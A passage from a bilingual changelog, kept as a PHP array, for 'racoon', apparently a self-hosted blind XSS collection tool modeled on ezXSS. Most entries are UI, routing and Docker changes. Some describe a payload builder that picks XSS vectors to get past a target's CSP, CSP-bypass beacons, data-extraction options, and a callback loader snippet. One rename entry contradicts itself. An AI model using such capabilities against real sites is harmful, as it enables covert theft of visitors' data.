            'en' => 'The crawl of the local ezXSS dashboard was ported into racoon systematically. The header became a single row like ezXSS, and every page now opens with a pagehead holding the uppercase page title on the left and the right aligned pill nav on the same row, reusing the title each page already passed to the layout so duplicated in-page headings were removed. The Overview was rebuilt into two stat cards (Reports with a seven day chip, and Sessions holding clients and requests) plus three Most common panels for Origins, IPs, and Payloads with working metric selectors. A new Reports page lives at reports.php with search, payload filter, the sequentially numbered table, and paging, and a Reports pill joined the main navigation. The functions remain racoon own, the structure follows ezXSS.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Shell mengikuti anatomi ezXSS 5.0 dengan branding racoon',
            'en' => 'Shell follows the ezXSS 5.0 anatomy with racoon branding',
        ],
        'body' => [
            'id' => 'Struktur header utama diselaraskan dengan ezXSS 5.0 hasil crawl langsung dari dashboard lokal: baris atas berisi logo racoon di kiri dan ikon cari, pemilih tema, bahasa, serta avatar profil bundar di kanan. Baris kedua berisi nav pill rata kanan dengan pill halaman aktif solid memakai warna aksen tema. Tombol cari membuka command palette yang sudah ada. Font seluruh tema diganti ke IBM Plex Sans dan IBM Plex Mono (file woff2 disalin dari instalasi ezXSS lokal) supaya tipografinya sama persis, sementara warna tiap tema tetap memakai variabel temanya sendiri.',
            'en' => 'The main header structure now follows ezXSS 5.0, crawled directly from the local dashboard: the top row holds the racoon logo on the left and the search icon, theme picker, language switch, and round profile avatar on the right. The second row holds the right aligned pill nav with the active page pill filled in the theme accent color. The search button opens the existing command palette. Fonts across all themes switched to IBM Plex Sans and IBM Plex Mono (woff2 files copied from the local ezXSS install) so the typography matches exactly, while each theme keeps its own color variables.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Halaman Payload dirapikan mengikuti anatomi ezXSS',
            'en' => 'Payloads page tidied up following the ezXSS anatomy',
        ],
        'body' => [
            'id' => 'Daftar payload sekarang berupa tabel rapi berisi Payload, Pemilik, Halaman, Filter, Mode, dan Laporan, lengkap dengan pencarian dan tombol Buat payload baru. Klik Detail membuka baris detail berisi deskripsi, identifier, halaman, koleksi aktif, filter, dan snippet. Form buat payload terbagi menjadi panel dua kolom: Yang dikumpulkan dan Perilaku, Ekstrak halaman tambahan dan Filter izinkan atau tolak, lalu Custom JS sebelum kirim dan setelah kirim berdampingan. Toggle koleksi tampil sebagai switch, dan baris CSP-bypass beacons menandai fallback yang selalu aktif di collector.',
            'en' => 'The payload list is now a tidy table with Payload, Owner, Pages, Filters, Mode, and Reports columns, complete with search and a Create new payload button. Clicking Detail opens a detail row holding the description, identifier, pages, active collection items, filters, and snippet. The create form is split into two column panels: Collect and Behaviour, Extract extra pages and Allow or deny filters, then Custom JS before send and after send side by side. Collection toggles render as switches, and the CSP-bypass beacons row marks the fallback that is always active in the collector.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'builder',
        'title' => [
            'id' => 'Kolom CSP inline dicabut, modal Auto-pick jadi satu satunya pintu',
            'en' => 'Inline CSP field removed, the Auto-pick modal is now the only door',
        ],
        'body' => [
            'id' => 'Kolom CSP target inline di bawah builder diduplikasi oleh modal Auto-pick, jadi kolom itu dan tombol Analisis dan pilihnya dicabut. Analisis CSP sekarang hanya lewat modal Auto-pick. File CSS builder juga dinaikkan ke v9 karena nama file v8 yang sama membuat browser memakai CSS lama yang tidak menengahkan modal.',
            'en' => 'The inline CSP target field under the builder duplicated the Auto-pick modal, so that field and its Analyze and pick button were removed. CSP analysis now goes through the Auto-pick modal only. The builder CSS file was also bumped to v9, because keeping the same v8 filename made browsers reuse the old stylesheet that did not center the modal.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'builder',
        'title' => [
            'id' => 'Auto-pick builder kini memakai modal analisis CSP seperti ezXSS',
            'en' => 'Builder auto-pick now uses a CSP analysis modal like ezXSS',
        ],
        'body' => [
            'id' => 'Tombol Auto-pick di builder payload sebelumnya memilih vektor acak tanpa membuka apa pun. Sekarang tombol itu membuka modal Auto-pick vector from CSP: tempel header Content-Security-Policy atau meta tag target, tekan Buka vektor, dan builder menganalisisnya untuk memilih mode dan vektor yang tepat. Kolom CSP inline dan tombol Analisis dan pilih tersambung ke modal yang sama. Perilaku memilih acak dihapus.',
            'en' => 'The Auto-pick button in the payload builder used to choose a random vector without opening anything. It now opens an Auto-pick vector from CSP modal: paste the target Content-Security-Policy headers or meta tag, press Open vector, and the builder analyzes them to select the right mode and vector. The inline CSP field and its Analyze and pick button feed the same modal. The random pick behavior was removed.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'report',
        'title' => [
            'id' => 'Ikon racoon pindah ke pil nomor report',
            'en' => 'Racoon icon moved next to the report number pill',
        ],
        'body' => [
            'id' => 'Ikon racoon sebagai tombol kembali ke dashboard sekarang berada di dalam pil tengah baris navigasi, tepat di samping teks Report #12 dari 36. Bar header atas yang kosong dicabut. Pil dan ikonnya memakai variabel tema halaman report sehingga terselaraskan di semua tema.',
            'en' => 'The racoon icon that links back to the dashboard now sits inside the centered pill of the navigation row, right beside the Report #12 of 36 text. The empty top header bar was removed. The pill and icon use the report page theme variables, so they stay aligned under every theme.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'report',
        'title' => [
            'id' => 'Navigasi report diperbaiki, ikon racoon jadi tombol dashboard',
            'en' => 'Report navigation fixed, racoon icon is now the dashboard button',
        ],
        'body' => [
            'id' => 'Tombol Sebelumnya dan Berikutnya di halaman report sebelumnya menunjuk ke /reports/reports/<nomor> sehingga membalas 404. Semua URL report sekarang absolut (/reports/<nomor>) dari sumber mana pun. Header halaman report juga dirapikan: tombol teks Dasbor dan label Laporan dicabut, ikon racoon di kiri menjadi satu satunya tombol kembali ke dashboard.',
            'en' => 'The Previous and Next buttons on the report page pointed at /reports/reports/<number> and returned 404. Every report URL is now absolute (/reports/<number>) from any source page. The report page header was tidied up as well: the Dashboard text button and the Report label are gone, and the racoon icon on the left is now the single way back to the dashboard.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'report',
        'title' => [
            'id' => 'Report kini bernomor urut seperti ezXSS',
            'en' => 'Reports are now sequentially numbered like ezXSS',
        ],
        'body' => [
            'id' => 'Setiap report mendapat nomor urut permanen yang tidak pernah dipakai ulang. Report lama diberi nomor sesuai urutan waktu masuknya, report baru otomatis menerima nomor berikutnya. URL report menjadi /reports/<nomor>, lengkap dengan posisi dari total report dan navigasi sebelumnya berikutnya di halaman report. URL lama report.php?id=... tetap bisa dibuka dan otomatis diarahkan ke URL bernomor.',
            'en' => 'Every report now gets a permanent sequence number that is never reused. Older reports were numbered in their arrival order, and new reports automatically receive the next number. Report URLs are now /reports/<number>, complete with position out of the total and previous/next navigation on the report page. Old report.php?id=... links still open and redirect to the numbered URL automatically.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'public',
        'title' => [
            'id' => 'Teks akses di Tools dibuat netral untuk instalasi publik',
            'en' => 'Access texts on Tools made neutral for public installations',
        ],
        'body' => [
            'id' => 'Peta ekosistem di halaman Tools sekarang ditulis untuk instalasi publik, bukan untuk satu instalasi pribadi. Contoh host memakai racoon.domainkamu.com dan waf.domainkamu.com. Setiap orang menjalankan racoon di localhost dan tunnel mereka sendiri, dengan peran yang sama persis seperti ezXSS 5.0, hanya seluruh tools di dalamnya berasal dari ekosistem racoon. Rilis publik sebagai cloning bersih untuk komunitas GitHub disiapkan setelah perbaikan yang sedang berjalan selesai.',
            'en' => 'The ecosystem map on the Tools page is now written for public installations, not for one private setup. Example hosts use racoon.domainkamu.com and waf.domainkamu.com. Everyone runs racoon on their own localhost and their own tunnel, in exactly the same role as ezXSS 5.0, with every tool inside coming from the racoon ecosystem. A public release as a clean clone for the GitHub community is being prepared once the current round of fixes is complete.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'lane',
        'title' => [
            'id' => 'Pagar host untuk index.php',
            'en' => 'Host guard for index.php',
        ],
        'body' => [
            'id' => 'Host waf sekarang hanya melayani konsol. / dan /index.php di host itu redirect ke waf.php, halaman blind redirect ke host racoon, dan /waf.php di host racoon redirect balik ke host waf. Landing index.php hanya milik dashboard blind.',
            'en' => 'The waf host now serves only the console. Its / and /index.php redirect to waf.php, blind app pages redirect to the racoon host, and /waf.php on the racoon host redirects back to the waf host. The index.php landing belongs to the blind dashboard.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'tray',
        'title' => [
            'id' => 'Quit tray tidak lagi mematikan WAF',
            'en' => 'Quitting the tray no longer stops the WAF',
        ],
        'body' => [
            'id' => 'Menu Quit sekarang hanya menutup panel tray. Layanan racoon-waf tetap hidup dari systemd. Satu satunya menu yang mematikan layanan adalah Stop WAF.',
            'en' => 'The Quit menu now only closes the tray panel. The racoon-waf service keeps running under systemd. The only menu item that stops the service is Stop WAF.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'lane',
        'title' => [
            'id' => 'Instance publik diganti nama racoon_skyProxy',
            'en' => 'Public instance renamed to racoon_skyProxy',
        ],
        'body' => [
            'id' => 'Jalur callback sekarang bernama racoon_skyProxy di launcher, config, unit systemd, dan header respons. Plugin di instance ini tetap OFF: yang mati hanya mesin inspeksinya. Fungsi proxy tidak berubah, ia tetap meneruskan /p.php dan /beacon.php ke origin.',
            'en' => 'The callback lane is now named racoon_skyProxy in its launcher, config, systemd unit, and response header. Its plugin stays OFF: only the inspection engine is disabled. The proxy itself is unchanged and still forwards /p.php and /beacon.php to the origin.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'dns',
        'title' => [
            'id' => 'Host legacy racoon dan public dipensiunkan',
            'en' => 'Legacy racoon and public hosts retired',
        ],
        'body' => [
            'id' => 'Kedua host legacy instalasi ini sudah tidak melayani apa pun. Tunnel clone dihapus dari Cloudflare dan record DNS keduanya dihapus lewat API. Instalasi publik memakai pola snippet yang sama, misalnya //racoon.domainkamu.com/p.php?slug=racoon.',
            'en' => 'Neither legacy host of this installation serves anything anymore. The clone tunnel was deleted from Cloudflare and both of its DNS records were removed through the API. Public installations use the same snippet pattern, for example //racoon.domainkamu.com/p.php?slug=racoon.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'purge',
        'title' => [
            'id' => 'Image SafeLine dan Putter dipurge, folder SafeLine dicabut',
            'en' => 'SafeLine and Putter images purged, SafeLine folder removed',
        ],
        'body' => [
            'id' => 'Tujuh image chaitin-safeline dan image Putter dihapus dari Docker, sekitar 4,3 GB kembali ke disk. Docker engine dan image lain tetap berjalan. Data postgres SafeLine dan folder racoonwan/ diarsip ke quarantine sebelum dicabut dari proyek.',
            'en' => 'The seven chaitin-safeline images and the Putter image were removed from Docker, returning about 4.3 GB to disk. The Docker engine and the remaining images stay untouched. The SafeLine postgres data and the racoonwan/ folder were archived to quarantine before being removed from the project.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'unit',
        'title' => [
            'id' => 'Unit systemd racoon-* diganti racoon-*',
            'en' => 'Systemd units renamed from racoon-* to racoon-*',
        ],
        'body' => [
            'id' => 'Semua unit layanan sekarang memakai nama racoon-: racoon-app, racoon_skyProxy, racoon-dashboard, racoon-waf, dan racoon-skyx. Timer backup, logrotate, Nexus batch, dan restore drill ikut diganti namanya.',
            'en' => 'Every service unit now carries a racoon- name: racoon-app, racoon_skyProxy, racoon-dashboard, racoon-waf, and racoon-skyx. The backup, logrotate, Nexus batch, and restore drill timers were renamed as well.',
        ],
    ],
    [
        'date' => '2026-12-14',
        'tag' => 'ui',
        'title' => [
            'id' => 'Dropdown profil dirapikan, popup versi ditambahkan',
            'en' => 'Profile dropdown tidied up, version popup added',
        ],
        'body' => [
            'id' => 'Teks self-host sekarang tinggal di kepala dropdown profil. Catatan dan menu Admin pindah dari nav utama ke seksi ADMIN dan PERSONAL dalam dropdown. Popup VERSION STATUS ala ezXSS ditambahkan untuk GitHub racoon, isinya masih placeholder dan akan diisi nanti.',
            'en' => 'The self-host text now lives in the profile dropdown header. Notes and the Admin menu moved from the main nav into ADMIN and PERSONAL sections inside the dropdown. An ezXSS style VERSION STATUS popup was added for the racoon GitHub repo; its contents are placeholders for now.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'security',
        'title' => [
            'id' => 'Form login dan logout kini memakai path /manage',
            'en' => 'Login form and logout now use the /manage path',
        ],
        'body' => [
            'id' => 'Form login (kakiput dan 2FA), link batal, dan redirect logout sekarang memakai path /manage yang sama dengan pintu masuk dashboard, sementara /login.php tetap diblokir 404. Uji: form pada /manage memposting ke /manage, logout redirect ke /manage, login via POST /manage berhasil dan /dashboard membalas 200 setelah login.',
            'en' => 'The login form (normal and 2FA), the cancel link, and the logout redirect now use the /manage path, the same as the dashboard entry gate, while /login.php stays blocked with 404. Test: the form on /manage posts to /manage, logout redirects to /manage, login via POST /manage succeeds and /dashboard returns 200 after login.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Command palette tidak lagi menyisipkan entry racoonWAF yang menunjuk host publik',
            'en' => 'Command palette no longer injects a racoonWAF entry pointing at the public WAF host',
        ],
        'body' => [
            'id' => 'Entri hardcoded racoonWAF di palette (menunjuk https://waf.domainkamu.com/waf.php) dihapus karena host itu sudah tidak terlayani setelah penguncian tunnel. Entri /waf.php dari nav tetap muncul di palette.',
            'en' => 'The hardcoded racoonWAF entry in the palette (pointing at https://waf.domainkamu.com/waf.php) was removed because that host no longer serves anything after the tunnel lockdown. The /waf.php entry from the nav still appears in the palette.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Link konsol WAF dan halaman racoonwan di rapikan ke path relatif',
            'en' => 'WAF console and racoonwan links now use relative paths',
        ],
        'body' => [
            'id' => 'Pada racoonwan.php tautan Konsol racoonWAF kini /waf.php, dan pada waf.php tautan Telemetri & Flows kini /racoonwan.php, mengikuti jalur host yang dipakai oleh konsole itu.',
            'en' => 'On racoonwan.php the link to the racoonWAF console now points at /waf.php, and on waf.php the link to Telemetry & Flows now points at /racoonwan.php, following the host routing used by that console.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'public',
        'title' => [
            'id' => 'Kata kunci saluran tidak menyebut domain pribadi',
            'en' => 'Copy strings no longer mention the personal domain',
        ],
        'body' => [
            'id' => 'String waf.subtitle dan payloads.identifier_invalid kini memakai contoh domainkamu (waf.domainkamu.com dan racoon.domainkamu.com) sesuai konvensi instalasi publik.',
            'en' => 'The waf.subtitle and payloads.identifier_invalid strings now use domainkamu examples (waf.domainkamu.com and racoon.domainkamu.com) following the public installation convention.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Image Docker Apache + SSL ditambahkan (porting ezXSS #156)',
            'en' => 'Docker Apache + SSL image added (port of ezXSS #156)',
        ],
        'body' => [
            'id' => 'Ditambahkan Dockerfile php:8-apache (mod rewrite/ssl, VirtualHost 80 untuk ACME challenge dan 443 untuk sertifikat Lets Encrypt), docker-compose.yml dengan domain dari .env (default racoon.domainkamu.com) dan mapping port loopback 8080/8443 agar tidak bentrok ezXSS di :80 host, .env.example, serta entrypoint yang menjalankan certbot sekali saat boot dengan fallback sertifikat self-signed. APP_URL kini dapat dibaca dari environment, dan akses langsung /login.php diblokir 404 lewat guard THE_REQUEST sementara /manage tetap jadi pintu resmi. Tanpa MySQL: data tetap berkas JSON di volume racoon-data. Uji: docker build, smoke test /manage 200 di http dan https, /login.php langsung 404, /dashboard 302 ke /manage, probe APP_URL dari env terbaca di container.',
            'en' => 'Added a php:8-apache Dockerfile (rewrite/ssl modules, port-80 VirtualHost for the ACME challenge, port-443 VirtualHost serving the Lets Encrypt certificate), docker-compose.yml with the domain from .env (default racoon.domainkamu.com) and loopback 8080/8443 port mapping so it does not clash with ezXSS on host :80, .env.example, and an entrypoint that runs certbot once at boot with a self-signed fallback. APP_URL can now be read from the environment, and direct /login.php access is blocked with 404 via a THE_REQUEST guard while /manage stays the official gate. No MySQL: data stays JSON files in the racoon-data volume. Test: docker build, smoke tests (/manage 200 over http and https, direct /login.php 404, /dashboard 302 to /manage, APP_URL env probe read inside the container).',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'security',
        'title' => [
            'id' => 'Gerbang login dipindah dari /manage ke /racoon',
            'en' => 'Login gate moved from /manage to /racoon',
        ],
        'body' => [
            'id' => 'RAC_LOGIN_PATH diganti dari manage menjadi racoon sehingga pintu login lokal menjadi /racoon (mis. http://localhost:8099/racoon); rule di httpd.conf host dan deploy/apache/racoon-rewrites.conf (Docker) disinkronkan. Form login, logout, dan redirect auth mengikuti konstanta, jadi tidak ada path hardcoded yang tertinggal. /manage tidak lagi menjadi gerbang (jatuh ke handler identifier lama), /login.php tetap 404, dan /dashboard anonim kini me-redirect ke /racoon. Uji: apache configtest OK, service racoon-app restart, GET /racoon 200 dengan form action /racoon, POST dummy ditolak halus kembali ke form, smoke test Docker /racoon 200.',
            'en' => 'RAC_LOGIN_PATH changed from manage to racoon so the local login gate is now /racoon (e.g. http://localhost:8099/racoon); the rewrite rules in the host httpd.conf and deploy/apache/racoon-rewrites.conf (Docker) were synced. The login form, logout, and auth redirects follow the constant, so no hardcoded path was left behind. /manage is no longer the gate (it falls through to the legacy identifier handler), /login.php stays 404, and anonymous /dashboard now redirects to /racoon. Test: apache configtest OK, racoon-app service restarted, GET /racoon 200 with form action /racoon, dummy POST rejected gracefully back to the form, Docker smoke test /racoon 200.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Setelah login URL bersih /dashboard, bukan lagi index.php',
            'en' => 'After login the URL is the clean /dashboard, no longer index.php',
        ],
        'body' => [
            'id' => 'Semua redirect sukses login di login.php (sudah-login, login biasa, 2FA, termasuk respons JSON AJAX) kini mengarah ke /dashboard alih-alih index.php, dan index.php mendapat guard: akses langsung ke file itu me-redirect 302 ke /dashboard. Rewrite internal /dashboard -> index.php tidak terpengaruh karena pengecekan memakai REQUEST_URI yang tetap /dashboard. Address bar tidak lagi menampilkan nama file mesin dashboard setelah login atau refresh. Uji: user sementara login POST 302 lalu /dashboard 200, /racoon saat sudah login 302 ke /dashboard, /index.php anonim 302 ke /dashboard, smoke test Docker sama; user uji dan jejak auditnya dibersihkan.',
            'en' => 'All successful-login redirects in login.php (already logged in, normal login, 2FA, including the AJAX JSON responses) now point to /dashboard instead of index.php, and index.php gained a guard: direct access to that file 302-redirects to /dashboard. The internal /dashboard -> index.php rewrite is unaffected because the check uses REQUEST_URI, which stays /dashboard. The address bar no longer shows the dashboard engine filename after login or refresh. Test: temporary-user login POST 302 then /dashboard 200, /racoon while logged in 302 to /dashboard, anonymous /index.php 302 to /dashboard, same Docker smoke results; the test user and its audit traces were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Tema default RaCoon, bahasa default Indonesia, copy dihumanisasi',
            'en' => 'RaCoon default theme, Indonesian default language, copy humanized',
        ],
        'body' => [
            'id' => 'Tema default (tanpa cookie racoon_theme) diganti dari dracula ke racoon di layout dashboard dan konsol WAF, termasuk fallback JS dan alias lama cobra; pilihan tema eksplisit pengguna tetap dihormati. Bahasa default tetap Indonesia, dan lang_boot kini dipanggil di boot() sehingga judul dan heading halaman langsung mengikuti bahasa pada request yang sama saat ganti bahasa (sebelumnya tertinggal satu request). Dua placeholder pencarian versi Inggris yang masih berbahasa Indonesia diperbaiki. Copy UI diaudit memakai panduan humanizer: sapaan formal Anda diganti kamu di empat tempat, label pemisah em-dash diganti titik dua di 14 kunci, opener Catatan yang staging dibuang, dan deskripsi autopick builder ditulis ulang lebih alami. Paritas kunci ID/EN tetap 1110/1110. Uji: guest dan dashboard default lang id + data-theme racoon, switch EN satu request langsung konsisten di judul dan badan, cookie dracula eksplisit tetap berlaku, smoke test Docker menunjukkan default yang sama.',
            'en' => 'The default theme (with no racoon_theme cookie) changed from dracula to racoon in the dashboard layout and the WAF console, including the JS fallbacks and the legacy cobra alias; an explicit user theme choice is still respected. The default language stays Indonesian, and lang_boot now runs inside boot() so page titles and headings follow the language on the very same request when switching (previously they lagged one request behind). Two English search placeholders that were still Indonesian were fixed. UI copy was audited with the humanizer guide: formal Anda address became kamu in four places, em-dash label separators became colons across 14 keys, a staged Catatan opener was dropped, and the builder autopick description was rewritten more naturally. ID/EN key parity stays 1110/1110. Test: guest and dashboard defaults render lang id + data-theme racoon, a single-request EN switch is consistent in title and body, an explicit dracula cookie still applies, and the Docker smoke test shows the same defaults.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Nav utama Dasbor/Payloads/Laporan dipindah ke header',
            'en' => 'Primary nav (Dashboard/Payloads/Reports) moved into the header',
        ],
        'body' => [
            'id' => 'Menu Dasbor, Payloads, Laporan, Sesi, racoonWAF, Pantau, dan Lab dipindah dari baris pagehead ke dalam header utama (di antara brand dan kontrol kanan) di lib/layout.php, sehingga berlaku serentak di semua halaman dashboard yang memakai shell bersama, termasuk Telemetry & Flows. Baris pagehead kini hanya berisi judul halaman. Rule pill di assets/style.css digeneralisasi dari .pagehead .topnav menjadi .topnav dengan spesifikasi yang sama (padding 8px 15px, ikon 16px, gap 7px, transisi 180ms, hanya variabel tema); di lebar sempit (<=1180px) nav wrap ke barisnya sendiri di dalam header tanpa overflow clipping agar dropdown Pantau/Lab tetap terlihat. Selector command palette disesuaikan ke .topbar .topnav dan versi style.css dibump ke v21. Halaman standalone yang memang disengaja terpisah (detail laporan/public share dan konsol waf.php) tidak berubah. Uji: user sementara login lalu memeriksa dashboard, payloads, reports, sessions, tools, pengaturan, racoonwan (admin sementara), dan tema racoon/ares/ezXSS.ui — nav selalu tepat satu di dalam header sebelum kontrol kanan, pagehead hanya judul, status aktif benar per halaman, dropdown unik; smoke test Docker login 302 dan nav tampil di dashboard; user uji dan jejak auditnya dibersihkan.',
            'en' => 'The Dashboard, Payloads, Reports, Sessions, racoonWAF, Pantau, and Lab menu items moved from the pagehead row into the main header (between the brand and the right-hand controls) in lib/layout.php, so the change applies at once to every dashboard page using the shared shell, including Telemetry & Flows. The pagehead row now carries only the page title. The pill rules in assets/style.css were generalized from .pagehead .topnav to .topnav with the same spec (8px 15px padding, 16px icons, 7px gap, 180ms transitions, theme variables only); at narrow widths (<=1180px) the nav wraps onto its own row inside the header with no overflow clipping, so the Pantau/Lab dropdowns stay visible. The command palette selector now targets .topbar .topnav and style.css was bumped to v21. Intentionally standalone pages (report detail/public share and the waf.php console) are unchanged. Test: a temporary user logged in and checked dashboard, payloads, reports, sessions, tools, settings, racoonwan (temporary admin), and the racoon/ares/ezXSS.ui themes — exactly one nav inside the header before the right controls, pagehead title-only, correct active state per page, unique dropdown ids; Docker smoke login 302 with the nav rendering; the test user and its audit traces were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Entrypoint Docker memperbaiki kepemilikan berkas data lama (chown -R)',
            'en' => 'Docker entrypoint recursively fixes pre-existing data file ownership',
        ],
        'body' => [
            'id' => 'docker-entrypoint.sh kini memakai chown -R pada /var/www/racoon-data saat boot. Sebelumnya hanya direktorinya yang diubah pemiliknya; berkas lama di dalam bind mount (mis. users.json hasil bin/user.php lewat docker exec sebagai root) tetap root-owned, sehingga Apache (www-data) gagal membuka store pada login POST dan beacon — Permission denied di store.php berujung HTTP 500. Uji: container dengan users.json root-owned menghasilkan login 500 sebelum restart, lalu 302 ke /dashboard setelah restart dengan entrypoint baru, dan dashboard tampil normal. Catatan: user yang dibuat lewat docker exec setelah container naik tetap perlu restart container (atau chown manual) agar kepemilikannya diperbaiki.',
            'en' => 'docker-entrypoint.sh now runs chown -R on /var/www/racoon-data at boot. Previously only the directory ownership was changed; pre-existing files inside the bind mount (e.g. users.json created by bin/user.php via docker exec as root) stayed root-owned, so Apache (www-data) failed to open the store on login POST and beacon writes — Permission denied in store.php ending in HTTP 500. Test: a container with a root-owned users.json returned login 500 before restart, then 302 to /dashboard after restart with the new entrypoint, dashboard rendering normally. Note: a user created via docker exec after the container is up still needs a container restart (or a manual chown) for ownership to be repaired.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Pemilih tema pindah ke dropdown profil sebagai panel kotak tema',
            'en' => 'Theme picker moved into the profile dropdown as a theme-box panel',
        ],
        'body' => [
            'id' => 'Select tema standalone di header utama dihapus dan diganti baris Tema di section PERSONAL dropdown profil (menampilkan nama tema aktif di sisi kanan). Klik baris itu membuka panel tema sebagai layer kedua di samping dropdown profil: grid 2x2 kotak Dracula, RaCoon, Ares, ezXSS.ui, masing-masing dengan preview mini palet temanya sendiri dan tanda centang pada tema aktif. Klik kotak langsung menerapkan tema (cookie + localStorage seperti sebelumnya) dan menyinkronkan centang serta label tema aktif tanpa menutup panel. Panel sengaja tidak memakai handler data-toggle generik di app.js (handler itu akan menutup dropdown profil), melainkan handler sendiri dengan stopPropagation, Escape berlapis (pertama menutup panel, kedua menutup profil), dan MutationObserver agar panel ikut tertutup kapan pun dropdown profil ditutup (klik luar, trigger profil, popup versi). Lebar dropdown profil kini memakai variabel --profile-dd-w (252px) yang dipakai bersama untuk posisi panel; di layar <=640px panel tampil melapisi area dropdown. Header compact di halaman login tetap memakai select karena tidak ada dropdown profil di sana; konsol waf.php yang standalone juga tetap memakai select sendiri. Kunci i18n baru theme.title (Tema/Theme) ditambahkan, paritas ID/EN kini 1111/1111; style.css dibump ke v22. Uji: user sementara memeriksa dashboard, payloads, dan dashboard EN — tidak ada select tema di header, toggle dan panel hadir sekali, empat kotak berurutan dengan RaCoon aktif, label Tema/Theme benar; keenam script inline lolos node --check; smoke test Docker sama dan halaman login tamu tetap menampilkan select; user uji dan jejak auditnya dibersihkan.',
            'en' => 'The standalone theme select in the main header was removed and replaced by a Theme row in the PERSONAL section of the profile dropdown (showing the active theme name on the right). Clicking that row opens the theme panel as a second layer beside the profile dropdown: a 2x2 grid of Dracula, RaCoon, Ares, ezXSS.ui boxes, each with a mini preview of its own palette and a check mark on the active theme. Clicking a box applies the theme immediately (cookie + localStorage as before) and syncs the check mark and active-theme label without closing the panel. The panel deliberately does not use the generic data-toggle handler in app.js (that handler would close the profile dropdown), but its own handler with stopPropagation, layered Escape (first press closes the panel, second closes the profile), and a MutationObserver so the panel closes whenever the profile dropdown closes (outside click, profile trigger, version pop). The profile dropdown width now uses the shared --profile-dd-w variable (252px) that also positions the panel; on screens <=640px the panel overlays the dropdown area. The compact login header keeps its select because there is no profile dropdown there; the standalone waf.php console also keeps its own select. A new i18n key theme.title (Tema/Theme) was added, ID/EN parity is now 1111/1111; style.css bumped to v22. Test: a temporary user checked dashboard, payloads, and the English dashboard — no theme select in the header, exactly one toggle and panel, four boxes in order with RaCoon active, Tema/Theme labels correct; all six inline scripts pass node --check; the Docker smoke test matches and the guest login page still shows its select; the test user and its audit traces were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Pantau dilebur ke Lab, ikon Laporan baru, palette mengikuti tema',
            'en' => 'Pantau merged into Lab, new Reports icon, palette follows the theme',
        ],
        'body' => [
            'id' => 'Tiga penyelarasan shell. Pertama, grup Pantau dihapus dari nav header; Proxy dan Alur (Flows) kini menjadi dua item pertama di dropdown Lab, dan tombol Lab ikut menyala aktif saat membuka proxy.php atau flows.php — command palette (Ctrl+K) tetap menemukannya karena link-nya masih di dalam topnav. Kedua, ikon menu Laporan diganti dari list burger menjadi dokumen bertumpuk dengan kaca pembesar (ikon filesearch baru bergaya stroke yang sama): dua lembar kertas di belakang, dokumen dengan sudut terlipat dan garis teks, serta loop kaca pembesar di pojok kiri bawah. Ketiga, warna khas palette Ctrl+K yang sebelumnya hardcoded navy (#0d1526, #16283f, #263d5c) di blok style inline layout_footer dipindah ke assets/style.css dan ditulis ulang dengan variabel tema saja: kotak memakai --card, input --bg dengan ring fokus --accent, baris aktif memakai color-mix accent 18% di atas --card, href dan hint --muted. Hasilnya tampilan khas itu konsisten di semua tema — di tema default racoon kotak tampak slate gelap seperti sebelumnya dengan baris aktif beraksen biru dan ring fokus cyan, di tema lain warnanya mengikuti aksen tema tersebut. style.css dibump ke v23. Uji: user sementara memeriksa dashboard (ID dan EN), proxy.php, dan flows.php — teks dan id Pantau serta ikon matanya hilang total, dropdown Lab berisi tujuh item dengan Proxy dan Alur di dua teratas, tombol Lab dan link aktif benar di kedua halaman itu, ikon filesearch tampil di nav Laporan, tidak ada lagi hex hardcoded palette di HTML dan script inline lolos node --check; smoke test Docker sama; user uji dan jejak auditnya dibersihkan.',
            'en' => 'Three shell alignments. First, the Pantau group was removed from the header nav; Proxy and Flows are now the first two items in the Lab dropdown, and the Lab button also lights up active on proxy.php and flows.php — the Ctrl+K command palette still finds them because the links remain inside the topnav. Second, the Reports nav icon changed from the burger list to stacked documents with a magnifier (a new filesearch icon in the same stroke style): two sheets behind, a document with a folded corner and text lines, and a magnifier loop at the bottom-left. Third, the Ctrl+K palette signature colors that were previously hardcoded navy (#0d1526, #16283f, #263d5c) in an inline style block in layout_footer moved to assets/style.css rewritten with theme variables only: the box uses --card, the input --bg with an --accent focus ring, the active row color-mix of 18% accent over --card, and hrefs/hints --muted. The result keeps that signature look consistent across themes — in the default racoon theme the box is dark slate as before with a blue-accented active row and cyan focus ring, while other themes follow their own accent. style.css bumped to v23. Test: a temporary user checked dashboard (ID and EN), proxy.php, and flows.php — Pantau text, id, and eye icon are gone, the Lab dropdown holds seven items with Proxy and Flows on top, the Lab button 